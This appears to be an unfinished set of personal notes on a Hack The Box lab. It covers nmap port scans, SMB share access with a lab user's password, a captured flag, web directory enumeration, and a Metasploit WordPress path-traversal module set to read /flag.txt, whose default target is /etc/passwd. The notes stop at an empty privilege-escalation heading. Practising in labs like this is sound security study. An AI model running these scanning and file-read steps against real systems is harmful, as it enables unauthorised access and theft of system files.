```
nmap -Pn --min-rate 5000 -T4 -p- 10.129.109.18
Starting Nmap 7.95 ( https://nmap.org ) at 2026-07-19 17:03 EDT
Nmap scan report for 10.129.109.18
Host is up (7.9s latency).
Not shown: 64352 filtered tcp ports (no-response), 1177 closed tcp ports (reset)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 29.11 seconds
```
```
(root㉿kali)-[~/Desktop/HTB/sts]
└─# nmap -Pn -sV -sC -p 8080 10.129.109.18 
Starting Nmap 7.95 ( https://nmap.org ) at 2026-07-19 17:18 EDT
Nmap scan report for 10.129.109.18
Host is up (1.0s latency).

PORT     STATE SERVICE VERSION
8080/tcp open  http    Apache Tomcat
|_http-open-proxy: Proxy might be redirecting requests
|_http-title: Apache Tomcat

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 29.48 seconds
```

```
root㉿kali)-[~/Desktop/HTB/sts]
└─# nmap -sV -p- -Pn 10.129.110.173
Starting Nmap 7.95 ( https://nmap.org ) at 2026-07-20 14:37 EDT
Nmap scan report for 10.129.110.173
Host is up (0.60s latency).
Not shown: 65528 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 3.0.3
22/tcp   open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.1 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http        Apache httpd 2.4.41 ((Ubuntu))
139/tcp  open  netbios-ssn Samba smbd 4
445/tcp  open  netbios-ssn Samba smbd 4
2323/tcp open  telnet      Linux telnetd
8080/tcp open  http        Apache Tomcat
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 3014.26 seconds
```
```
root㉿kali)-[~/Desktop/HTB/sts]
└─# smbclient -L \\\\10.129.110.222 -U bob
Password for [WORKGROUP\bob]:
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        users           Disk      
        IPC$            IPC       IPC Service (gs-svcscan server (Samba, Ubuntu))
Reconnecting with SMB1 for workgroup listing.
smbXcli_negprot_smb1_done: No compatible protocol selected by server.
Protocol negotiation to server 10.129.110.222 (for a protocol between LANMAN1 and NT1) failed: NT_STATUS_INVALID_NETWORK_RESPONSE
Unable to connect with SMB1 -- no workgroup available

pass: Welcome1
```
```
smbclient \\\\10.129.110.222\\users -U bob
```
<img width="2128" height="1000" alt="image" src="https://github.com/user-attachments/assets/db684241-5cc2-400f-83bd-9d568ef24489" />

```
(root㉿kali)-[~/Desktop/HTB/sts]
└─# cat flag.txt               
dceece590f3284c3866305eb2473d099
```

# Web Enumeration
```
gobuster dir -u http://154.57.164.72:32333 -w /usr/share/seclists/Discovery/Web-Content/common.txt
```
<img width="2132" height="1172" alt="image" src="https://github.com/user-attachments/assets/6ed2b26b-0616-4c2a-a8ea-85920132dd70" />

<img width="1734" height="1556" alt="image" src="https://github.com/user-attachments/assets/f11e5472-717b-4d0b-9815-4e0f19f964f3" />

<img width="1986" height="378" alt="image" src="https://github.com/user-attachments/assets/7c6a527a-9fe5-4431-8062-2286ccbf8285" />

<img width="1838" height="952" alt="image" src="https://github.com/user-attachments/assets/52640919-174f-43ae-851c-18c169dee4ad" />

<img width="1282" height="538" alt="image" src="https://github.com/user-attachments/assets/2d056216-ddde-42ad-83a2-bbad4750e59b" />

<img width="1760" height="520" alt="image" src="https://github.com/user-attachments/assets/f2cdfadf-ac43-4b1d-866a-09d35707a44e" />

# Public Exploits

```
(root㉿kali)-[~/Desktop/HTB/sts]
└─# nmap -A 154.57.164.81                             
Starting Nmap 7.95 ( https://nmap.org ) at 2026-07-21 13:47 EDT
Nmap scan report for 154-57-164-81.static.isp.htb.systems (154.57.164.81)
Host is up (0.13s latency).
Not shown: 913 filtered tcp ports (no-response), 86 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
53/tcp open  domain  Unbound
| dns-nsid: 
|   NSID: dac07 (6461633037)
|_  id.server: dac07
Aggressive OS guesses: Linux 3.0 (87%), HP P2000 G3 NAS device (87%), Android 5.0.1 (Linux 3.10) (87%), Amazon Fire TV (87%), QNAP QTS 5.0 (Linux 5.10) (87%), Linux 2.6.32 (87%), Linux 3.2 (87%), Linux 3.8 (87%), Linux 4.10 (87%), Android TV OS 11 (Linux 4.19) (87%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 15 hops

TRACEROUTE (using port 21571/tcp)
HOP RTT       ADDRESS
1   19.14 ms  192.168.0.1
2   3.45 ms   10.10.20.1
3   9.46 ms   192.168.192.57
4   42.16 ms  10.161.6.1
5   21.42 ms  10.56.86.73
6   ...
7   63.79 ms  157.119.185.48.summitiig.net (157.119.185.48)
8   ... 9
10  223.88 ms be4.core3.par2.he.net (184.104.193.5)
11  ...
12  223.92 ms be6.core2.ams2.he.net (184.104.197.186)
13  223.92 ms hack-the-box-ltd.e0-1.switch2.ams2.he.net (216.66.83.99)
14  196.77 ms 149.6.129.245
15  195.54 ms 154-57-164-81.static.isp.htb.systems (154.57.164.81)

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 36.98 seconds
```

<img width="2402" height="926" alt="image" src="https://github.com/user-attachments/assets/66e0abf7-2fb7-43a9-9489-24e4220a8328" />


```
msf > search wordpress 2.7.10

Matching Modules
================

   #  Name                                               Disclosure Date  Rank    Check  Description
   -  ----                                               ---------------  ----    -----  -----------
   0  auxiliary/scanner/http/wp_simple_backup_file_read  .                normal  No     WordPress Simple Backup File Read Vulnerability


Interact with a module by name or index. For example info 0, use 0 or use auxiliary/scanner/http/wp_simple_backup_file_read

msf > use auxiliary/scanner/http/wp_simple_backup_file_read
msf auxiliary(scanner/http/wp_simple_backup_file_read) > show options

Module options (auxiliary/scanner/http/wp_simple_backup_file_read):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   DEPTH      6                yes       Traversal Depth (to reach the root folder)
   FILEPATH   /etc/passwd      yes       The path to the file to read
   Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]. Supported proxies: socks4
                                         , socks5, socks5h, http, sapni
   RHOSTS                      yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-
                                         metasploit.html
   RPORT      80               yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing connections
   TARGETURI  /                yes       The base path to the wordpress application
   THREADS    1                yes       The number of concurrent threads (max one per host)
   VHOST                       no        HTTP server virtual host


View the full module info with the info, or info -d command.

msf auxiliary(scanner/http/wp_simple_backup_file_read) > set RHOST 154.57.164.81
RHOST => 154.57.164.81
msf auxiliary(scanner/http/wp_simple_backup_file_read) > set RPORT 30143
RPORT => 30143

msf auxiliary(scanner/http/wp_simple_backup_file_read) > set FILEPATH /flag.txt
FILEPATH => /flag.txt
msf auxiliary(scanner/http/wp_simple_backup_file_read) > exploit
[+] File saved in: /root/.msf4/loot/20260721141112_default_154.57.164.81_simplebackup.tra_114832.txt
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
msf auxiliary(scanner/http/wp_simple_backup_file_read) > cat /root/.msf4/loot/20260721141112_default_154.57.164.81_simplebackup.tra_114832.txt

```
<img width="2650" height="1386" alt="image" src="https://github.com/user-attachments/assets/b2f58c30-d84c-4e3c-ab9c-d9a9bbdcdde2" />


<img width="1632" height="184" alt="image" src="https://github.com/user-attachments/assets/477de516-d304-4a15-afa6-55406e9be69f" />

<img width="2650" height="352" alt="image" src="https://github.com/user-attachments/assets/6b323d7c-1300-487a-847c-bec39917664e" />
<img width="1998" height="178" alt="image" src="https://github.com/user-attachments/assets/0074758d-2549-404e-b311-c0d97147069d" />

# Privilege Escalation


